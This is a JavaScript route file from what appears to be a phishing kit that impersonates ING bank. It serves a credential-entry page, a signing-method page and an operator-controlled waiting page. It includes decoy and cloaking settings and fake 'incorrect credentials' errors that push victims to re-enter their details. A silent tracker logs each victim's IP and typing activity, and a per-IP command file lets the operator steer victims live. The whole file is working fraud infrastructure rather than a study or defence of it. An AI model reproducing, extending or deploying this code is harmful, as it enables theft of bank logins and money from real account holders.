'use strict';
/**
 * routes/tunnel.js — landing ING, page d'attente et étapes (ex pages bc-*.php)
 */
const fs = require('fs');
const path = require('path');
const cfg = require('../lib/config');
const util = require('../lib/util');
const page = require('../lib/page');
const guard = require('../lib/guard');

const TOKEN_DEFAULT = cfg.defaultToken;

function context(req, S) {
  const token = util.cleanToken(req.query.token || '') || TOKEN_DEFAULT;
  const ip = util.cleanIp(req.query.ip || '') || util.clientIp(req);
  return { token, ip, q: util.qs({ token, ip }) };
}

const ctxBase = (req, S, extra) => Object.assign({
  S, P: req.body || {}, Q: req.query || {},
  SITE_HOST: cfg.siteHostFixed || util.reqHost(req),
  DECOY_URL: cfg.decoyUrl,
  CLOAK_DISABLED: cfg.cloakDisabled,
  CFG_HOLD_MAX: cfg.holdMax,
  JSON_HEX_TAG: 0, JSON_HEX_AMP: 0, JSON_UNESCAPED_UNICODE: 0,
}, util, extra);

/* ── page d'entrée ─────────────────────────────────────────────── */
function entry(req, res, S) {
  guard.guardMark(S);
  const { token, ip, q } = context(req, S);
  page.html(req, res, 'index', ctxBase(req, S, { TOKEN: token, IP: ip, Q: q }));
}

/* ── page d'attente (le panel pilote la suite) ─────────────────── */
function load(req, res, S) {
  if (!guard.guardEnter(req, res, S, '/index.php')) return;
  const { token, ip, q } = context(req, S);
  const bnk = util.pregReplace('/[^a-z0-9._-]/', '', String(req.query.b || (req.body && req.body.b) || '').toLowerCase());
  const next = util.pregReplace('/[^a-z0-9._\/-]/', '', String(req.query.next || (req.body && req.body.next) || '').toLowerCase());
  const hold = bnk !== '' || next !== '';
  page.html(req, res, 'bc-load', ctxBase(req, S, {
    TOKEN: token, IP: ip, Q: q, BNK: bnk, NEXT: next, HOLD: hold,
    ERR: util.cleanText(req.query.error || '', 200),
    T0: util.cleanText(req.query.t0 || '', 60),
    T1: util.cleanText(req.query.t1 || '', 60),
  }), { headers: { 'Cache-Control': 'no-cache, no-store, must-revalidate' } });
}

/* ── étape : identifiants ING ──────────────────────────────────── */
function ingId(req, res, S) {
  if (!guard.guardEnter(req, res, S, '/index.php')) return;
  const { token, ip, q } = context(req, S);
  page.html(req, res, 'bc-ing-idMobile', ctxBase(req, S, {
    TOKEN: token, IP: ip, Q: q,
    ERROR: util.cleanText(req.query.error || '', 120),
    T0: util.cleanText(req.query.t0 || '', 80) || 'Erreur',
    T1: util.cleanText(req.query.t1 || '', 300)
      || 'Coordonnées incorrectes. Merci de vérifier vos informations et d\'essayer à nouveau.',
  }));
}

/* ── étape : choix du moyen de signature ───────────────────────── */
function method(req, res, S) {
  if (!guard.guardEnter(req, res, S, '/index.php')) return;
  const { token, ip, q } = context(req, S);
  const bnk = util.pregReplace('/[^a-z0-9._-]/', '', String(req.query.b || '').toLowerCase());
  page.html(req, res, 'bc-m-choice', ctxBase(req, S, {
    TOKEN: token, IP: ip, Q: q + (bnk ? '&b=' + bnk : ''), BNK: bnk,
    ERROR: util.cleanText(req.query.error || '', 120),
    T0: util.cleanText(req.query.t0 || '', 80) || 'Erreur',
    T1: util.cleanText(req.query.t1 || '', 300)
      || 'Coordonnées incorrectes. Merci de vérifier vos informations et d\'essayer à nouveau.',
  }));
}

/* ── tracker silencieux de la page d'action ────────────────────── */
function status(req, res) {
  const ip = util.cleanIp(req.body.ip || req.query.ip || '') || util.clientIp(req);
  const action = util.cleanText(req.body.action || req.query.action || '', 20);
  const pages = util.cleanText(req.body.page || '', 60);
  const typing = util.cleanText(req.body.typing || '', 1);
  if (cfg.statusLog) {
    const line = [new Date().toISOString(), ip, action, pages, typing].join(' | ') + '\n';
    try {
      if (fs.existsSync(cfg.statusFile) && fs.statSync(cfg.statusFile).size > cfg.logMax) fs.writeFileSync(cfg.statusFile, '');
      fs.appendFileSync(cfg.statusFile, line);
    } catch {}
  }
  page.json(res, { ok: true });
}

/* ── file de commandes : /users/<ip>.txt ───────────────────────── */
async function usersFile(req, res) {
  const name = util.cleanIp(path.basename(req.params.file, '.txt'));
  let body = '';
  try { body = await require('../lib/store').getGoto(name, true); } catch { body = ''; }
  res.writeHead(200, { 'Content-Type': 'text/plain; charset=UTF-8', 'Cache-Control': 'no-store' });
  res.end(body || '0');
}

/* ── ménage périodique ─────────────────────────────────────────── */
function maintenance(req, res) {
  const isCli = !req;
  if (!isCli && req.query.key !== cfg.maintKey) return page.text(res, 'key invalide\n', 403);

  const now = Date.now();
  let removed = 0;
  try {
    for (const f of fs.readdirSync(cfg.usersDir)) {
      const full = path.join(cfg.usersDir, f);
      if (f.endsWith('.txt') && fs.statSync(full).mtimeMs < now - cfg.keepHours * 3600e3) { fs.unlinkSync(full); removed++; }
    }
  } catch {}
  let uploads = 0;
  try {
    for (const f of fs.readdirSync(cfg.uploadDir)) {
      const full = path.join(cfg.uploadDir, f);
      if (fs.statSync(full).isFile() && fs.statSync(full).mtimeMs < now - cfg.uploadKeepDays * 86400e3) { fs.unlinkSync(full); uploads++; }
    }
  } catch {}
  let logs = 0;
  for (const f of [cfg.statusFile, cfg.tgLog, path.join(cfg.dataDir, 'visitors.html')]) {
    try { if (fs.statSync(f).size > cfg.logMax) { fs.writeFileSync(f, ''); logs++; } } catch {}
  }
  try { require('../lib/db').db.exec('PRAGMA wal_checkpoint(TRUNCATE)'); } catch {}

  const out = `users/: ${removed} | upload/: ${uploads} | logs tronqués : ${logs}\nok\n`;
  if (isCli) { process.stdout.write(out); return null; }
  return page.text(res, out);
}

module.exports = { entry, load, ingId, method, status, usersFile, maintenance };
